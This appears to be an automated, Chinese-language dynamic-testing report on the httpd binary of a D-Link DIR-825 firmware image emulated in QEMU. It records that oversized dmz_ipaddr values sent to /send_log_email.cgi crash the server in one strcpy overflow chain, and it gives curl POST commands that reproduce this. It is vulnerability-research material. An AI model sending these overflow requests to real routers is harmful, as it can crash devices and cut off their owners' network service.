# 动态验证（待人工复核）

- 目标：`/home/vboxuser/dir825-rootfs-clean-20261228e/sbin/httpd`
- 架构 / 运行时：mips / chroot+qemu-mips
- 端口：80
- 对照组：no-crash

> `no-listener` 表示服务没起来，**不是**「没有漏洞」；
> `no-crash` 只表示这一发没打出崩溃，也不等于安全；
> `auth-required` 表示被登录页/401/403 挡住，请求没进入业务 handler。

## 链 16 · `set_basic_api` → strcpy[bof]

- 结论：**动态崩溃**
- 源：get_cgi(dmz_ipaddr) · via `v16` · 端点 `/send_log_email.cgi`

| 载荷 | 结果 | 细节 |
|---|---|---|
| `dmz_ipaddr` = `AAAAAAAAAAAAAA…（64B）` | 未崩溃 |  |
| `dmz_ipaddr` = `AAAAAAAAAAAAAA…（200B）` | 未崩溃 |  |
| `dmz_ipaddr` = `AAAAAAAAAAAAAA…（512B）` | 未崩溃 |  |
| `dmz_ipaddr` = `AAAAAAAAAAAAAA…（1024B）` | 未崩溃 |  |
| `dmz_ipaddr` = `AAAAAAAAAAAAAA…（2048B）` | 崩溃 |  |

```
curl -sS -X POST "http://192.168.0.1:80/send_log_email.cgi" -H "Host: 192.168.0.1:80" -H "Content-Type: application/x-www-form-urlencoded" -H "Connection: close" --data "dmz_ipaddr=AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
```

## 链 7 · `set_basic_api` → strcpy[bof]

- 结论：**未打出崩溃**
- 源：get_cgi(dmz_ipaddr) · via `a2` · 端点 `/send_log_email.cgi`

| 载荷 | 结果 | 细节 |
|---|---|---|
| `dmz_ipaddr` = `AAAAAAAAAAAAAA…（64B）` | 未崩溃 |  |
| `dmz_ipaddr` = `AAAAAAAAAAAAAA…（200B）` | 未崩溃 |  |
| `dmz_ipaddr` = `AAAAAAAAAAAAAA…（512B）` | 未崩溃 |  |
| `dmz_ipaddr` = `AAAAAAAAAAAAAA…（1024B）` | 未崩溃 |  |
| `dmz_ipaddr` = `AAAAAAAAAAAAAA…（2048B）` | 未崩溃 |  |

```
curl -sS -X POST "http://192.168.0.1:80/send_log_email.cgi" -H "Host: 192.168.0.1:80" -H "Content-Type: application/x-www-form-urlencoded" -H "Connection: close" --data "dmz_ipaddr=AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
```

